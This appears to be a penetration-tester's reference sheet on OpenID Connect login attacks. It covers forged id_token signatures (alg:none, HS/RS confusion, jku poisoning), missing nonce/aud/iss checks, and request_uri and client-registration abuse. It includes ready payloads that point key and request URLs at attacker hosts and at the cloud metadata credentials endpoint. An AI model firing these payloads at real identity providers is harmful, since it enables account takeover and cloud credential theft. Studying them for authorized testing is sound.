# OpenID Connect (OIDC) — Identity-Layer Attacks

OIDC adds an **identity layer** on top of OAuth: the AS (now an **OpenID Provider**) issues a
signed **`id_token`** (a JWT) asserting *who the user is*. The RP's login decision rides on
that token's **signature + claims**. Every bug here is a missing validation. Foundation:
[OIDC Core §3.1.3.7 (ID Token Validation)](https://openid.net/specs/openid-connect-core-1_0.html#IDTokenValidation).
JWT-signature attack *mechanics* (`alg:none`, HS/RS confusion, `kid`/`jwk`/`jku` smuggling,
cracking) live in **`../jwt`** — this file covers how OIDC *uses* them and the
OIDC-specific validations. Legend: `‹…›` placeholder · `▸` · `⚑` · `★`.

---

## What the RP MUST validate (each absence is a finding)

For every `id_token` the RP accepts it must check: **(1)** signature (against the OP's JWKS,
correct `alg`); **(2)** `iss` == the expected OP; **(3)** `aud` contains the RP's
`client_id`; **(4)** `azp` == `client_id` when multiple audiences; **(5)** `exp`/`iat`/
`nbf` time window; **(6)** `nonce` == the value the RP sent; **(7)** for hybrid,
`at_hash`/`c_hash` bind the front-channel token/code. Walk this list against your target —
skip-testing each one is the methodology.

```
id_token = BASE64URL(header) . BASE64URL(claims) . signature
header : {"alg":"RS256","kid":"‹k›"}            ← alg/kid → signature attacks (../jwt)
claims : {"iss":"https://op","sub":"‹userid›","aud":"‹client_id›","azp":"‹client_id›",
          "exp":..,"iat":..,"nonce":"‹echoed›","email":"u@x","email_verified":true}
```

---

## §1 — Signature validation flaws (→ `../jwt` for the forging mechanics)

**▸ `alg:none`** — set header `alg` to `none`/`None`/`nOnE`, drop the signature. If the RP
decodes without verifying, forge any `sub`/`email`. The classic OIDC-login forgery.

**▸ HS/RS confusion ★** — the OP signs RS256; re-sign the token **HS256** using the OP's
*public* key (from `jwks_uri`/cert) as the HMAC secret. RPs that call a `verify(token, key)`
without pinning the algorithm accept it. Full recipe in `../jwt`.

**▸ Signature simply not checked** — some RPs `base64`-decode the claims and trust them.
Garble the signature; if login still works, there is no verification at all.

**▸ `jku` / `jwks_uri` poisoning + SSRF ★** — if the RP/OP resolves signing keys from a URL
in the token header (`jku`) or a configurable `jwks_uri`, host your own JWKS and sign with
the matching private key.
```json
{"alg":"RS256","jku":"https://‹YOUR-HOST›/jwks.json","kid":"k1"}
```
Even when key-forgery is blocked (allowlist), the fetch itself is **SSRF** — point it at
`http://169.254.169.254/latest/meta-data/` or an internal host and watch your collaborator.
Bypass allowlists with an open redirect on an allowed host or `@`/`#` host tricks (see `03`
§A). ([jku injection](https://jwt-arsenal.pages.dev/knowledge-base/jku-injection/).)

**▸ `kid` injection / `jwk` header** — `kid` path-traversal to a predictable key file, or
embed an attacker `jwk` directly in the header. Mechanics in `../jwt`.

---

## §2 — Claim-validation flaws

**▸ Missing `nonce` → `id_token` replay ★.** The RP sends no `nonce` (or never verifies it
against the session). Capture any `id_token` for the victim (another RP, a log, an earlier
flow) and replay it. `nonce` is the OIDC anti-replay binding — its absence is directly
exploitable.

**▸ `nonce` not bound / reused.** Present but static or accepted twice → replay.

**▸ `aud` not validated ★.** The RP accepts an `id_token` whose `aud` is a *different*
`client_id`. If you can obtain a token for any client at the same OP (register your own
client; most OPs let you), you can log into the target RP with it. Confused-deputy class.

**▸ `iss` not validated.** The RP doesn't check the issuer → present a token from an OP you
control (or your own `/register`ed client at a provider the RP federates with). Combine with
`jku`/metadata SSRF for full forgery.

**▸ `azp` ignored.** With a multi-valued `aud`, the authorized party (`azp`) must equal the
RP's `client_id`; RPs that ignore it accept cross-client tokens.

**▸ Time not enforced (`exp`/`nbf`/`iat`).** Replay an expired token; or a huge-skew window.

**▸ `at_hash` / `c_hash` not checked (hybrid/implicit).** The front-channel `id_token`
carries a hash binding it to the `access_token`/`code`. If unverified, **substitute** a
mismatched `access_token`/`code` from another session/user — token-substitution ATO.

**▸ `sub` vs `email` identity-mapping.** The stable identity is `iss`+`sub`. RPs that key
accounts on `email` (mutable, reassignable, spoofable across IdPs) are vulnerable to the
linking/collision chains in `06`. Trusting `email` without `email_verified:true` is the
single most common OIDC-login ATO.

---

## §3 — Request-object & discovery attacks

**▸ `request_uri` SSRF (JAR by reference).** [JAR/RFC 9101](https://datatracker.ietf.org/doc/html/rfc9101)
lets `/authorize` take `request_uri=‹URL›`; the OP fetches it server-side.
```
/authorize?client_id=‹C›&request_uri=http://169.254.169.254/latest/meta-data/
/authorize?client_id=‹C›&request_uri=https://‹YOUR-HOST›/req.jwt     (host a malicious request object)
```
Blind SSRF even if the object is rejected; a full redirect/`scope` override if the object's
params override the query ones.

**▸ Unsigned / overridable `request` object.** The OP accepts an unsigned `request` JWT, or
params inside it override validated query params → smuggle `redirect_uri`/`scope`/`client_id`.

**▸ Discovery / metadata spoofing.** If the RP fetches the OP's
`/.well-known/openid-configuration` or `jwks_uri` from a configurable/attacker-influenced
issuer, point it at your metadata (your `authorization_endpoint`, `jwks_uri`) → you become
the OP. Also pull the target's discovery doc to read
`id_token_signing_alg_values_supported` (look for `none`/`HS256`), `response_types_supported`,
`scopes_supported`, and whether dynamic registration is on.

---

## §4 — Dynamic Client Registration abuse

[RFC 7591](https://datatracker.ietf.org/doc/html/rfc7591) `/register` takes attacker-supplied
URLs — each is a lever:
```http
POST /register HTTP/1.1
Content-Type: application/json

{"redirect_uris":["https://‹YOUR-HOST›/cb"],
 "jwks_uri":"http://169.254.169.254/latest/meta-data/iam/security-credentials/",
 "sector_identifier_uri":"https://‹YOUR-HOST›/sector.json",
 "logo_uri":"http://internal-only.target/",
 "request_uris":["https://‹YOUR-HOST›/req.jwt"]}
```
- **`redirect_uris`** — register one you control (redirect poisoning without needing a §A bypass).
- **`jwks_uri`** — the OP fetches your keys → forge tokens for *your* client, then pivot via
  `aud`/`iss` flaws; also SSRF.
- **`sector_identifier_uri` / `logo_uri` / `request_uris`** — server-side fetches → SSRF
  (internal services, cloud metadata). The OP, not just RPs, must filter these
  ([Fett/Küsters/Schmitz OIDC analysis](https://arxiv.org/pdf/1704.08539)).
- **Open registration** — anyone minting clients is itself a finding (abuse, phishing with a
  trusted-looking `client_id`).

---

## §5 — OIDC logout & session

- **`post_logout_redirect_uri`** — same validation flaws as `redirect_uri` (§A) → open
  redirect on logout, or `id_token_hint` leakage.
- **Front/back-channel logout** endpoints that fetch attacker URLs → SSRF/CSRF.
- **`id_token_hint`** leakage via `Referer`/history on the logout URL.

---

## Quick OIDC test checklist

1. Pull `/.well-known/openid-configuration`; note signing algs, endpoints, registration.
2. Decode the `id_token`; try `alg:none`, HS/RS confusion, garbage-sig (`../jwt`).
3. Drop/alter `nonce`; replay an `id_token` cross-session.
4. Swap `aud`/`iss` to your own client/OP; check `azp`, `at_hash`/`c_hash`.
5. Fuzz `jku`/`jwks_uri`/`request_uri`/registration URLs → collaborator (SSRF) then internal.
6. Check how the RP maps the token to an account (`sub` vs `email`, `email_verified`) → `06`.

> Prefer proving login as your *own* second test user (forge *their* `sub`/`email`) over
> touching a real account. Route every SSRF to your own collaborator host.
